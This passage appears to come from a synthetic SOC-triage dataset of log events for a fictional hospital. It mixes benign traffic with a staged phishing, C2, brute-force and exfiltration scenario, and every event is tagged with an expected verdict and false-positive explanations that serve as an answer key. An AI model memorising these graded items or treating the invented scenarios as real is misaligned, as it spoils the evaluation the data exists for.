    raw: { "dns.question.type": "A", "dns.response_code": "NOERROR", "infoblox.view": "Internal", "infoblox.zone_type": "Forward", "action_result": "allowed" }
  },

  // ════════════════════════════════════════════════════════════════
  //  CHECK POINT NGFW - normal + suspicious outbound
  // ════════════════════════════════════════════════════════════════
  {
    id: "mc_fw_001", ts: "2026-05-10T07:20:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "informational",
    vendor: "Check Point NGFW", src_ip: "192.168.10.45", dst_ip: "52.96.12.14", dst_port: 443,
    protocol: "tcp",
    description: "Outbound HTTPS connection from WS-MED-045 to outlook.office365.com - allowed",
    raw: { "action": "Accept", "layer_name": "Network", "service_id": "HTTPS", "bytes": "124800", "action_result": "allowed" }
  },
  {
    id: "mc_fw_002", ts: "2026-05-10T08:44:30.000Z",
    // ⚠ ATTACK STEP 2c - Outbound HTTP to C2 IP (allowed - not in threat feed)
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Check Point NGFW", src_ip: "192.168.10.22", dst_ip: "198.51.100.157", dst_port: 80,
    protocol: "tcp",
    description: "Outbound HTTP connection from WS-MED-022 to 198.51.100.157 - uncategorized destination, review required",
    mitre_technique: "T1071.001", expected_verdict: "tp", is_detection: true,
    raw: { "action": "Accept", "layer_name": "Application & URL Filtering", "service_id": "HTTP", "client_outbound_bytes": "3481", "app_category": "Uncategorized", "action_result": "allowed" }
  },
  {
    id: "mc_fw_003", ts: "2026-05-10T09:30:00.000Z",
    // NOISE-003: was a blocked 4444 beacon to a Russian address, an infected-host lead taught as noise. A
    // workstation with a hard-coded public resolver is dropped by the DNS policy every day for harmless reasons.
    source: "firewall", event_type: "net_connection", severity: "low",
    vendor: "Check Point NGFW", src_ip: "192.168.10.88", dst_ip: "8.8.8.8", dst_port: 53,
    protocol: "udp",
    description: "WS-ICU-088 sent a DNS query straight to 8.8.8.8 - dropped, only the internal resolvers may query the internet",
    raw: { "action": "Drop", "layer_name": "Network", "rule_name": "Block external DNS", "service_id": "domain-udp", "action_result": "blocked" }
  },
  {
    id: "mc_fw_004", ts: "2026-05-10T10:00:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "informational",
    vendor: "Check Point NGFW", src_ip: "192.168.10.200", dst_ip: "40.112.72.205", dst_port: 443,
    protocol: "tcp",
    description: "Outbound HTTPS connection from SRV-MEDCORE-FILE01 to azure-backup.core.windows.net - backup traffic",
    raw: { "action": "Accept", "layer_name": "Network", "service_id": "HTTPS", "bytes": "44040192", "action_result": "allowed" }
  },
  {
    id: "mc_fw_005", ts: "2026-05-10T11:45:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Check Point NGFW", src_ip: "198.51.100.139", dst_ip: "192.0.2.220", dst_port: 3389,
    protocol: "tcp", expected_verdict: "fp",
    fp_explanation: "198.51.100.139 is a known internet-wide scanner IP that repeatedly probes MedCore's public IP range for exposed RDP services. Check Point's Threat Prevention layer dropped the connection at the perimeter before any handshake completed - no other telemetry from this IP correlates with a targeted or successful attempt.",
    description: "Inbound RDP scan from 198.51.100.139 to 192.0.2.220 - blocked, known scanner IP",
    raw: { "action": "Drop", "layer_name": "Threat Prevention", "protection_name": "Microsoft RDP Scan", "protection_type": "Scanner", "action_result": "blocked" }
  },
  {
    id: "mc_fw_006", ts: "2026-05-10T12:10:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "informational",
    vendor: "Check Point NGFW", src_ip: "192.168.50.15", dst_ip: "192.168.10.200", dst_port: 445,
    protocol: "tcp",
    description: "SMB connection from MED-DEVICE-VLAN to SRV-MEDCORE-FILE01 - file share access",
    raw: { "action": "Accept", "layer_name": "Network", "service_id": "Microsoft-DS", "action_result": "allowed" }
  },

  // ════════════════════════════════════════════════════════════════
  //  O365 / EXCHANGE - email traffic, SharePoint, Teams
  // ════════════════════════════════════════════════════════════════
  {
    id: "mc_o365_001", ts: "2026-05-10T07:50:00.000Z",
    source: "o365", event_type: "email_received", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "dr.vandijk@medcorehealth.org",
    network: { domain: "hl7.org" },
    description: "Newsletter email received from newsletter@hl7.org - delivered to dr.vandijk@medcorehealth.org",
    raw: {
      "data.office365.Operation": "MessageDelivered",
      "data.office365.ClientIP": "52.101.22.4",
      "data.office365.ResultStatus": "Delivered",
      "data.office365.MessageSizeBytes": "22528",
      "data.office365.ThreatTypes": "None",
      "email.from.address": "newsletter@hl7.org",
      "email.to.address": "dr.vandijk@medcorehealth.org",
      "email.subject": "HL7 Newsletter - May 2026",
      "email.spf": "pass",
      "email.dkim": "pass",
      "email.dmarc": "pass",
      "action_result": "allowed" }
  },
  {
    // ⚠ ATTACK STEP 0 - Phishing email delivered (ATP missed the .docm attachment)
    id: "mc_o365_002", ts: "2026-05-10T08:38:00.000Z",
    source: "o365", event_type: "email_received", severity: "high",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "dr.vandijk@medcorehealth.org",
    network: { domain: "medconference2026.org" },
    description: "Email with attachment MedConf2026_Schedule.docm received from agenda@medconference2026.org - delivered to dr.vandijk",
    mitre_technique: "T1566.001", expected_verdict: "tp", is_detection: true,
    raw: {
      "data.office365.Operation": "MessageDelivered",
      "data.office365.ClientIP": "198.51.100.106",
      "data.office365.ResultStatus": "Delivered",
      "data.office365.AttachmentCount": "1",
      "data.office365.AttachmentNames": "MedConf2026_Schedule.docm",
      "data.office365.ThreatTypes": "None",
      "data.office365.SenderDomain": "medconference2026.org",
      "email.from.address": "agenda@medconference2026.org",
      "email.to.address": "dr.vandijk@medcorehealth.org",
      "email.subject": "MedConf2026 Programme Schedule",
      "email.spf": "pass",
      "email.dkim": "fail",
      "email.dmarc": "fail",
      "action_result": "allowed" }
  },
  {
    id: "mc_o365_003", ts: "2026-05-10T09:10:00.000Z",
    source: "o365", event_type: "sharepoint_access", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "l.jansen@medcorehealth.org", src_ip: "198.51.100.153",
    description: "l.jansen accessed ICU_Protocol_v3.pdf on SharePoint /sites/clinical",
    raw: { "data.office365.Operation": "FileAccessed", "data.office365.SiteUrl": "/sites/clinical", "data.office365.ItemName": "ICU_Protocol_v3.pdf", "action_result": "allowed" }
  },
  {
    id: "mc_o365_004", ts: "2026-05-10T09:55:00.000Z",
    source: "o365", event_type: "email_received", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "n.smits@medcorehealth.org",
    network: { domain: "medcorehealth.org" },
    description: "HR email received from hr@medcorehealth.org - delivered to n.smits@medcorehealth.org",
    raw: {
      "data.office365.Operation": "MessageDelivered",
      "data.office365.ClientIP": "192.168.10.1",
      "data.office365.ResultStatus": "Delivered",
      "data.office365.ThreatTypes": "None",
      "email.from.address": "hr@medcorehealth.org",
      "email.to.address": "n.smits@medcorehealth.org",
      "email.subject": "May 2026 HR Bulletin - Staff Updates",
      "email.spf": "pass",
      "email.dkim": "pass",
      "email.dmarc": "pass",
      "action_result": "allowed" }
  },
  {
    id: "mc_o365_005", ts: "2026-05-10T11:30:00.000Z",
    source: "o365", event_type: "email_blocked", severity: "medium",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "r.bakker@medcorehealth.org",
    network: { domain: "rx-pharmacy-nl.com" },
    description: "Email with attachment invoice.exe from billing@rx-pharmacy-nl.com to r.bakker was quarantined by Exchange Online Protection",
    raw: {
      "data.office365.Operation": "SpamFiltered",
      "data.office365.ClientIP": "198.51.100.159",
      "data.office365.ResultStatus": "Quarantined",
      "data.office365.ThreatTypes": "Malware",
      "data.office365.AttachmentNames": "invoice.exe",
      "data.office365.DmarcResult": "Fail",
      "email.from.address": "billing@rx-pharmacy-nl.com",
      "email.to.address": "r.bakker@medcorehealth.org",
      "email.subject": "Invoice for Medical Supplies - April 2026",
      "email.spf": "fail",
      "email.dkim": "fail",
      "email.dmarc": "fail",
      "action_result": "blocked" }
  },
  {
    id: "mc_o365_006", ts: "2026-05-10T12:00:00.000Z",
    source: "o365", event_type: "sharepoint_access", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "dr.vandijk@medcorehealth.org", src_ip: "192.168.10.22",
    user_title: "Cardiologist",
    // NOISE-004: was a cardiologist opening the HR salaries workbook. The noise deck re-issues SharePoint opens for
    // other staff, so this row holds a document any clinician opens: the hospital-wide hygiene protocol.
    description: "dr.vandijk opened Hand_Hygiene_Protocol_v4.pdf on SharePoint /sites/Quality",
    raw: { "data.office365.Operation": "FileAccessed", "data.office365.SiteUrl": "/sites/Quality", "data.office365.ItemName": "Hand_Hygiene_Protocol_v4.pdf", "data.office365.UserAgent": "Microsoft Office/16.0", "action_result": "allowed" }
  },

  // ════════════════════════════════════════════════════════════════
  //  AZURE MONITOR - cloud ops, Key Vault, identity
  // ════════════════════════════════════════════════════════════════
  {
    id: "mc_az_001", ts: "2026-05-10T07:30:00.000Z",
    source: "cloud_azure", event_type: "cloud_api_call", severity: "informational",
    // Activity Log rows are control-plane writes and actions from the office's public address: a secret read is Key
    // Vault's own data-plane audit, a backup job read is not logged at all.
    vendor: "Azure Monitor", user_email: "k.devries@medcorehealth.org", src_ip: "192.0.2.220",
    description: "k.devries updated the access policy of kv-medcore-prod for the EMR integration app",
    raw: { "azure.activitylogs.operationName": "Microsoft.KeyVault/vaults/accessPolicies/write", "azure.resource.group": "rg-medcore-prod", "azure.resource.provider": "Microsoft.KeyVault", "azure.resource.name": "kv-medcore-prod", "azure.activitylogs.resultType": "Succeeded", "azure.activitylogs.identity.claims.upn": "k.devries@medcorehealth.org", "action_result": "allowed" }
  },
  {
    id: "mc_az_002", ts: "2026-05-10T08:00:00.000Z",
    source: "cloud_azure", event_type: "cloud_api_call", severity: "informational",
    vendor: "Azure Monitor",
    description: "Azure Backup on-demand backup of SQL-MedCore-DB01 started",
    raw: { "azure.activitylogs.operationName": "Microsoft.RecoveryServices/vaults/backupFabrics/protectionContainers/protectedItems/backup/action", "azure.resource.group": "rg-medcore-prod", "azure.resource.provider": "Microsoft.RecoveryServices", "azure.resource.name": "rsv-medcore-prod", "azure.activitylogs.resultType": "Succeeded", "action_result": "allowed" }
  },
  {
    id: "mc_az_003", ts: "2026-05-10T09:48:00.000Z",
    source: "cloud_azure", event_type: "cloud_api_call", severity: "medium",
    vendor: "Microsoft Entra ID", user_email: "dr.vandijk@medcorehealth.org", src_ip: "192.168.10.22",
    expected_verdict: "tp",
    description: "dr.vandijk's account queried the full Azure AD user directory - unusual for a clinical account",
    mitre_technique: "T1087.002",
    raw: { "azure.activitylogs.operationName": "Microsoft.Graph/users/read", "azure.resource.id": "/v1.0/users", "azure.activitylogs.resultType": "Succeeded", "azure.client_app": "Microsoft Office", "action_result": "allowed" }
  },
  {
    id: "mc_az_004", ts: "2026-05-10T11:00:00.000Z",
    source: "cloud_azure", event_type: "cloud_api_call", severity: "informational",
    vendor: "Azure Monitor", user_email: "k.devries@medcorehealth.org",
    description: "k.devries ran compliance scan on Azure Policy (NEN7510)",
    raw: { "azure.activitylogs.operationName": "Microsoft.PolicyInsights/policyStates/summarize", "azure.compliance_rate": "98%", "azure.activitylogs.resultType": "Succeeded", "action_result": "allowed" }
  },

  // ════════════════════════════════════════════════════════════════
  //  VPN / REMOTE ACCESS
  // ════════════════════════════════════════════════════════════════
  {
    id: "mc_vpn_001", ts: "2026-05-10T07:55:00.000Z",
    source: "vpn", event_type: "vpn_login", severity: "informational",
    vendor: "Cisco AnyConnect", user_email: "m.verhoeven@medcorehealth.org", src_ip: "198.51.100.164",
    description: "m.verhoeven connected VPN from Netherlands",
    raw: { "cisco.asa.message_id": "113039", "cisco.asa.session_type": "AnyConnect-Parent", "cisco.asa.tunnel_group": "Nurses-Full", "cisco.asa.client_os": "Windows 10", "action_result": "allowed" }
  },
  {
    id: "mc_vpn_002", ts: "2026-05-10T10:15:00.000Z",
    source: "vpn", event_type: "vpn_login", severity: "medium",
    vendor: "Cisco AnyConnect", user_email: "dr.peters@medcorehealth.org", src_ip: "198.51.100.165",
    expected_verdict: "escalate",
    description: "dr.peters connected VPN from Nigeria (unusual location)",
    mitre_technique: "T1078",
    raw: { "cisco.asa.message_id": "113039", "cisco.asa.session_type": "AnyConnect-Parent", "cisco.asa.tunnel_group": "Physicians-Full", "source.geo.country_iso_code": "NG", "source.geo.city_name": "Lagos", "action_result": "allowed" }
  },
  // ── False Positive Training Events ────────────────────────────────────────
  {
    id: "mc_fp_001", ts: "2026-05-10T08:00:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "medium",
    vendor: "Windows Security", user_email: "nurse.vandijk@medcorehealth.org", src_ip: "10.20.11.88",
    hostname: "NRS-TERM-088", expected_verdict: "fp",
    fp_explanation: "A nursing staff member attempted to log in with their old password at shift start - common on the first day of a new password rotation cycle. MedCore's AD policy rotates passwords every 60 days; a single failure from a known workstation at shift-start time is an expected pattern, not an attack.",
    description: "nurse.vandijk single login failure at shift start (password rotation)",
    raw: { "winlog.event_id": "4625", "winlog.event_data.TargetUserName": "nurse.vandijk", "winlog.event_data.TargetDomainName": "MEDCORE", "winlog.event_data.LogonType": "2", "winlog.event_data.Status": "0xC000006D", "winlog.event_data.SubStatus": "0xC000006A", "winlog.event_data.FailureReason": "%%2313", "winlog.event_data.WorkstationName": "NRS-TERM-088", "action_result": "blocked" }
  },
  {
    id: "mc_fp_002", ts: "2026-05-10T10:30:00.000Z",
    source: "cloud_azure", event_type: "cloud_api_call", severity: "medium",
    vendor: "Azure Activity Log", user_email: undefined, src_ip: undefined,
    expected_verdict: "fp",
    fp_explanation: "The MedCore scheduled backup job (Azure Backup / Recovery Services vault) copies a snapshot of patient records to the DR storage account several times a day. The 8 GB transfer is one of those scheduled copies. The managed identity (id-medcore-backup) only has blob read + DR-account write. This is scheduled infrastructure, not exfiltration.",
    description: "id-medcore-backup copied 8GB patient snapshot to the DR storage account",
    raw: { "azure.activitylogs.operationName": "MICROSOFT.STORAGE/STORAGEACCOUNTS/BLOBSERVICES/CONTAINERS/BLOBS/WRITE", "azure.activitylogs.event_category": "DataPlane", "azure.activitylogs.resultType": "Success", "azure.activitylogs.identity.claims_initiated_by_user.name": "id-medcore-backup", "azure.resource.group": "rg-medcore-dr", "azure.resource.provider": "MICROSOFT.STORAGE", "azure.resource.name": "stmedcoredreuw", "azure.bytes_transferred": "8589934592", "event.outcome": "success" }
  },
  {
    id: "mc_fp_003", ts: "2026-05-10T14:45:00.000Z",
    source: "edr", event_type: "process_create", severity: "medium",
    // Ran on a clinician's desk (WS-MED-045, a story victim host) while the explanation named the IT jump server.
    vendor: "SentinelOne", hostname: "WS-MED-IT-02", user_email: "admin.vandenberg@medcorehealth.org",
    src_ip: "192.168.10.102", expected_verdict: "fp",
    fp_explanation: "IT admin ran a PowerShell script to bulk-reset passwords for 30 nurse accounts ahead of a compliance audit. The script uses Set-ADAccountPassword in a loop - this matches 'password brute-force preparation' heuristics but is fully authorized (change CHG-MC-441). The admin account is a Tier-1 admin with MFA, running from IT's own admin workstation WS-MED-IT-02.",
    description: "admin.vandenberg bulk AD password reset (compliance audit prep)",
    process: { name: "powershell.exe", pid: 6700, parent_name: "explorer.exe", parent_pid: 5900, user: "admin.vandenberg", cmdline: "powershell.exe -File C:\\IT\\scripts\\Reset-NursePasswords.ps1 -OU 'OU=Nurses,DC=medcore,DC=nl'" },
    raw: { "s1.eventType": "Process Creation", "s1.detection.classification_source": "Engine", "process.code_signature.exists": true, "process.code_signature.trusted": true, "action_result": "allowed" }
  },

  // ── IT Verify events - MedCore ───────────────────────────────────────────────
  {
    id: "mc_itv_001", ts: "2026-05-10T08:55:00.000Z",
    source: "ad", event_type: "account_create", severity: "medium",
    vendor: "Windows Security",
    hostname: "DC-MED-NL01", user_email: "admin.vandenberg@medcorehealth.org",
    description: "admin.vandenberg created new AD account for locum physician",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Onboarding ticket ONB-MC-0814 from HR (Intake dept). Dr. Anita Sharma joining as locum for 4-week cardiac surgery rotation. Account created per standard clinical onboarding checklist with restricted access to clinical systems only.",
    raw: {
      "event.code": "4720", "user.name": "MC\\dr.asharma.locum",
      "winlog.event_data.SubjectUserName": "admin.vandenberg", "host.name": "DC-MED-NL01",
      "action_result": "success"
    }
  },
  {
    id: "mc_itv_002", ts: "2026-05-10T11:40:00.000Z",
    source: "ad", event_type: "group_modify", severity: "high",
    vendor: "Windows Security",
    hostname: "DC-MED-NL01", user_email: "admin.vandenberg@medcorehealth.org",
    description: "admin.vandenberg added svc-labsystem to Domain Admins",
    expected_verdict: "fp", is_detection: true,
    fp_explanation: "A service account joining Domain Admins is one of the strongest privilege-escalation signals in Active Directory, and it should always be checked. IT confirms change CHG-MC-0412: the laboratory information system upgrade needs svc-labsystem in Domain Admins for the installer's schema and GPO steps during today's maintenance window, approved by the CAB, with removal scheduled when the window closes. An approved, time-boxed change made by the named administrator is benign; the same 4728 with no ticket would be escalated.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: change CHG-MC-0412, approved by the change advisory board, adds svc-labsystem to Domain Admins for the laboratory information system upgrade during today's maintenance window, which is open now. admin.vandenberg is the engineer on the change and removal is scheduled for when the window closes.",
    raw: {
      "winlog.event_id": "4728",
      "winlog.event_data.SubjectUserName": "admin.vandenberg",
      "winlog.event_data.SubjectDomainName": "MEDCORE",
      "winlog.event_data.SubjectUserSid": "S-1-5-21-3813971456-2291087312-0-500",
      "winlog.event_data.MemberName": "svc-labsystem",
      "winlog.event_data.MemberSid": "S-1-5-21-3813971456-2291087312-0-1520",
      "winlog.event_data.TargetUserName": "Domain Admins",
      "winlog.event_data.MemberUpn": "svc-labsystem@medcorehealth.org",
      "winlog.event_data.TargetDomainName": "MEDCORE",
      "host.name": "DC-MED-NL01",
      "action_result": "success"
    }
  },
  {
    id: "mc_itv_003", ts: "2026-05-10T15:10:00.000Z",
    source: "ad", event_type: "account_modify", severity: "medium",
    vendor: "Windows Security",
    hostname: "DC-MED-NL01", user_email: "admin.vandenberg@medcorehealth.org",
    description: "admin.vandenberg re-enabled dr.hbosman account after 90-day dormancy",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Request INC-MC-2291 from dept head (Dr. Pietersen). Dr. H. Bosman returning from extended sick leave. HR approved account reactivation. Account will be re-reviewed in 30 days per MedCore access review policy.",
    raw: {
      "event.code": "4722", "user.name": "MC\\dr.hbosman",
      "winlog.event_data.SubjectUserName": "admin.vandenberg", "host.name": "DC-MED-NL01",
      "action_result": "success"
    }
  },

  // ── Normal auth-failure noise - MedCore ─────────────────────────────────────
  {
    id: "mc_fail_01", ts: "2026-05-10T07:12:00.000Z",
    source: "vpn", event_type: "vpn_failed", severity: "low",
    vendor: "Cisco AnyConnect", user_email: "dr.dejong@medcorehealth.org", src_ip: "198.51.100.166",
    user_title: "Cardiologist",
    description: "dr.dejong failed Cisco VPN authentication - expired token, re-authentication required",
    raw: { "cisco.asa.message_id": "113005", "event.outcome": "failure",
           "cisco.asa.reason": "Token expired", "cisco.asa.tunnel_group": "Clinical-VPN",
           "source.ip": "198.51.100.166", "action_result": "deny" }
  },
  {
    id: "mc_fail_02", ts: "2026-05-10T09:05:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "low",
    vendor: "Windows Security", hostname: "WS-MED-012",
    user_email: "l.willems@medcorehealth.org", src_ip: "10.20.3.12",
    user_title: "Clinical Nurse",
    description: "l.willems failed unlock on WS-MED-012 (Num Lock / bad password)",
    raw: { "event.code": "4625", "winlog.event_data.LogonType": "7", "winlog.event_data.SubStatus": "0xC000006A",
           "winlog.event_data.FailureReason": "Bad password on workstation unlock",
           "user.name": "MC\\lwillems", "host.name": "WS-MED-012", "action_result": "deny" }
  },
  {
    id: "mc_fail_03", ts: "2026-05-10T12:40:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "low",
    vendor: "Windows Security", hostname: "WS-NURS-022",
    user_email: "svc-ehr@medcorehealth.org", src_ip: "10.20.10.22",
    description: "The svc-ehr service account failed to log in to SRV-MEDCORE-EHR01 - service restart required",
    raw: { "event.code": "4625", "winlog.event_data.LogonType": "5", "winlog.event_data.SubStatus": "0xC000006A",
           "winlog.event_data.FailureReason": "Service account NTLM failure - password likely rotated",
           "user.name": "MC\\svc-ehr", "host.name": "WS-NURS-022", "action_result": "deny" }
  },

  // ── Brute-force attack events - MedCore ─────────────────────────────────────
  {
    id: "mc_bf_01", ts: "2026-05-10T10:15:00.000Z",
    source: "vpn", event_type: "vpn_failed", severity: "high",
    vendor: "Cisco AnyConnect", src_ip: "198.51.100.167",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "34 Cisco VPN authentication failures from 198.51.100.167 against 7 different usernames",
    raw: { "cisco.asa.message_id": "113005", "event.outcome": "failure",
           "cisco.asa.reason": "Authentication Failed", "cisco.asa.tunnel_group": "Clinical-VPN",
           "source.ip": "198.51.100.167", "source.geo.country_iso_code": "RU", "source.geo.city_name": "Saint Petersburg",
           "action_result": "deny" }
  },
  {
    id: "mc_bf_02", ts: "2026-05-10T10:18:00.000Z",
    source: "vpn", event_type: "vpn_failed", severity: "high",
    vendor: "Cisco AnyConnect", src_ip: "198.51.100.167",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "VPN authentication failures from 198.51.100.167 now total 68 and target dr.dejong, l.willems and admin.vandenberg",
    raw: { "cisco.asa.message_id": "113005", "event.outcome": "failure",
           "cisco.asa.reason": "AAA failure", "cisco.asa.tunnel_group": "Clinical-VPN",
           "source.ip": "198.51.100.167",
           "source.geo.country_iso_code": "RU", "action_result": "deny" }
  },
  {
    id: "mc_bf_03", ts: "2026-05-10T10:20:00.000Z",
    source: "ad", event_type: "account_lockout", severity: "high",
    vendor: "Windows Security", hostname: "DC-MED-NL01", src_ip: "198.51.100.167",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "Account dr.dejong locked out on DC-MED-NL01, caller computer 198.51.100.167",
    raw: { "event.code": "4740", "winlog.event_id": "4740",
           "winlog.channel": "Security", "winlog.computer_name": "DC-MED-NL01",
           "winlog.provider_name": "Microsoft-Windows-Security-Auditing",
           "winlog.event_data.TargetUserName": "dr.dejong",
           "winlog.event_data.TargetDomainName": "MEDCORE",
           "winlog.event_data.SubjectUserName": "DC-MED-NL01$",
           "winlog.event_data.SubjectUserSid": "S-1-5-18",
           "winlog.event_data.CallerComputerName": "\\\\198.51.100.167",
           "event.action": "account-locked-out", "host.name": "DC-MED-NL01",
           "action_result": "deny" }
  },
  {
    id: "mc_bf_04", ts: "2026-05-10T10:22:00.000Z",
    source: "firewall", event_type: "ids_blocked", severity: "high",
    vendor: "Check Point NGFW", src_ip: "198.51.100.167",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "Check Point IPS dropped inbound traffic from 198.51.100.167 on protection VPN Brute Force Attack",
    raw: { "protection_name": "VPN Brute Force Attack",
           "protection_type": "IPS", "severity": "3", "confidence_level": "5",
           "action": "Drop", "src": "198.51.100.167", "dst": "192.168.10.1",
           "svc": "443", "proto": "6", "protocol": "TCP",
           "inzone": "External", "outzone": "Internal",
           "layer_name": "Threat Prevention", "ProductName": "IPS",
           "source.ip": "198.51.100.167",
           "action_result": "blocked" }
  },

  // ── Bulk data copy - MedCore ─────────────────────────────────────────────────
  {
    id: "mc_copy_01", ts: "2026-05-10T01:00:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "SentinelOne", hostname: "SRV-MED-NAS01", user_email: "svc-backup@medcorehealth.org",
    src_ip: "10.50.1.10",
    description: "svc-backup copied 47 GB of clinical records to NAS-BACKUP-01 - scheduled incremental archive",
    process: { name: "robocopy.exe", pid: 2200, parent_name: "svchost.exe", parent_pid: 2100,
               user: "svc-backup", cmdline: "robocopy \\\\SRV-MED-EHR01\\records \\\\NAS-BACKUP-01\\ehr-archive /MIR /LOG:backup.log" },
    raw: {
      "s1.eventType": "Process Creation", "s1.threat.confidenceLevel": "trusted",
      "s1.file_bytes_copied": "50465865728", "s1.destination": "\\\\NAS-BACKUP-01\\ehr-archive",
      "action_result": "allowed" }
  },
  {
    id: "mc_copy_fp_01", ts: "2026-05-10T11:30:00.000Z",
    source: "edr", event_type: "process_create", severity: "low",
    vendor: "SentinelOne", hostname: "WS-MED-NL-042", user_email: "dr.smit@medcorehealth.org",
    user_title: "Cardiologist",
    src_ip: "10.50.2.42",
    description: "dr.smit exported 3,120 anonymized EHR records - ethics-committee-approved research",
    expected_verdict: "fp",
    fp_explanation: "Ethics committee and DPO approved dr.smit EHR export for Utrecht oncology study. Approval ref MED-DPO-2026-08. Records are fully anonymized.",
    process: { name: "ExportTool.exe", pid: 4410, parent_name: "explorer.exe", parent_pid: 3900,
               user: "dr.smit", cmdline: "ExportTool.exe --query oncology_2020_2025 --anonymise --out C:\\Research\\export.csv" },
    raw: {
      "s1.eventType": "Process Creation", "s1.threat.confidenceLevel": "trusted",
      "action_result": "allowed" }
  },
  {
    id: "mc_copy_atk_01", ts: "2026-05-10T19:14:00.000Z",
    source: "edr", event_type: "dlp_block", severity: "high",
    vendor: "SentinelOne", hostname: "WS-MED-NL-019", user_email: "n.bakker@medcorehealth.org",
    user_title: "Clinical Nurse",
    src_ip: "10.50.2.19",
    mitre_technique: "T1052.001", mitre_tactic: "Exfiltration",
    expected_verdict: "tp", is_detection: true,
    description: "SentinelOne blocked n.bakker from copying 8,400 patient records to a USB drive at 19:14",
    raw: {
      "s1.eventType": "Device Control",
      "s1.dlp_policy": "GDPR-Patient-PII", "s1.dlp_violation": "true",
      "file.name": "patient_records_export.csv", "file.size": "62914560",
      "action_result": "blocked" }
  },
  {
    id: "mc_copy_atk_02", ts: "2026-05-10T20:33:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Check Point NGFW", hostname: "SRV-MED-PACS01", src_ip: "192.168.10.220",
    mitre_technique: "T1048", mitre_tactic: "Exfiltration",
    expected_verdict: "tp", is_detection: true,
    description: "The PACS imaging server sent 22 GB of medical images over SFTP to an external IP",
    raw: {
      "appi_name": "SFTP",
      "action": "Accept", "client_outbound_bytes": "23622320128",
      "src": "192.168.10.220", "dst": "198.51.100.168",
      "svc": "22", "elapsed": "1820",
      "destination.geo.country_name": "Romania",
      "layer_name": "Network", "rule_name": "Internal-to-Any-Outbound",
      "proto": "6", "protocol": "TCP",
      "action_result": "allowed" }
  },

  // ── Email forwarding - MedCore (O365) ────────────────────────────────────────
  {
    id: "mc_fwd_01", ts: "2026-05-10T07:55:00.000Z",
    source: "o365", event_type: "account_modify", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "j.vandijk@medcorehealth.org", src_ip: "10.50.2.11",
    description: "j.vandijk created an Outlook rule forwarding on-call alerts to j.vandijk-mobile@medcorehealth.org",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirms request INC-MC-2207: j.vandijk asked to forward on-call alerts to their hospital mobile mailbox, which is a MedCore-owned address.",
    raw: {
      "data.office365.Operation": "New-InboxRule", "data.office365.UserId": "j.vandijk@medcorehealth.org",
      "data.office365.Parameters": "ForwardTo=j.vandijk-mobile@medcorehealth.org; SubjectContainsWords=on-call,alert,pager",
      "data.office365.ClientIP": "10.50.2.11", "action_result": "allowed" }
  },
  {
    id: "mc_fwd_fp_01", ts: "2026-05-10T06:58:00.000Z",
    source: "o365", event_type: "account_modify", severity: "low",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "dr.dejong@medcorehealth.org", src_ip: "192.0.2.220",
    user_title: "Cardiologist",
    // NOISE-009: was a forward of all mail to a personal Gmail address closed as benign. Patient mail leaving the
    // tenant is a privacy breach (GDPR / NEN 7510) whoever approved it, so the cover forward stays inside MedCore.
    description: "dr.dejong set her mailbox to forward to dr.vandijk, the cardiologist covering her maternity leave",
    expected_verdict: "fp",
    fp_explanation: "A mailbox forward is worth a look, because forwarding is how a mailbox takeover quietly collects mail. The record answers it: the destination is dr.vandijk@medcorehealth.org, a MedCore cardiologist, a copy stays in dr.dejong's own mailbox, the change came from the hospital's own network, and HR ticket MC-HR-0388 names dr.vandijk as the cover for dr.dejong's maternity leave. An internal, ticketed cover forward is benign. A forward to a personal or outside address would not be closed this way: patient mail leaving the tenant is a privacy incident for the DPO even with a manager's approval.",
    raw: {
      "data.office365.Operation": "Set-Mailbox", "data.office365.UserId": "dr.dejong@medcorehealth.org",
      "data.office365.Parameters": "ForwardingSmtpAddress=smtp:dr.vandijk@medcorehealth.org; DeliverToMailboxAndForward=true",
      "data.office365.ClientIP": "192.0.2.220",
      "action_result": "allowed" }
  },
  {
    id: "mc_fwd_atk_01", ts: "2026-05-10T22:11:00.000Z",
    source: "o365", event_type: "account_modify", severity: "high",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "sec-canary.icu@medcorehealth.org", src_ip: "198.51.100.175",
    user_title: "Security canary mailbox",
    mitre_technique: "T1114.003", mitre_tactic: "Collection",
    expected_verdict: "fp", is_detection: true,
    description: "An inbox rule on the sec-canary.icu mailbox forwards keyword-matched mail to an external protonmail.com address",
    fp_explanation: "A keyword-filtered forward to an external address is the classic BEC collection rule, so the alert is right to fire. The mailbox is the giveaway: sec-canary.icu is a security-owned canary account seeded with synthetic messages, not a clinician's mailbox, and IT confirms ticket SEC-MC-061, the quarterly purple-team test of the forwarding detection, run from the test vendor's address. Close it against the ticket; the same rule on a real staff mailbox would be an incident.",
    it_verify_result: "confirmed",
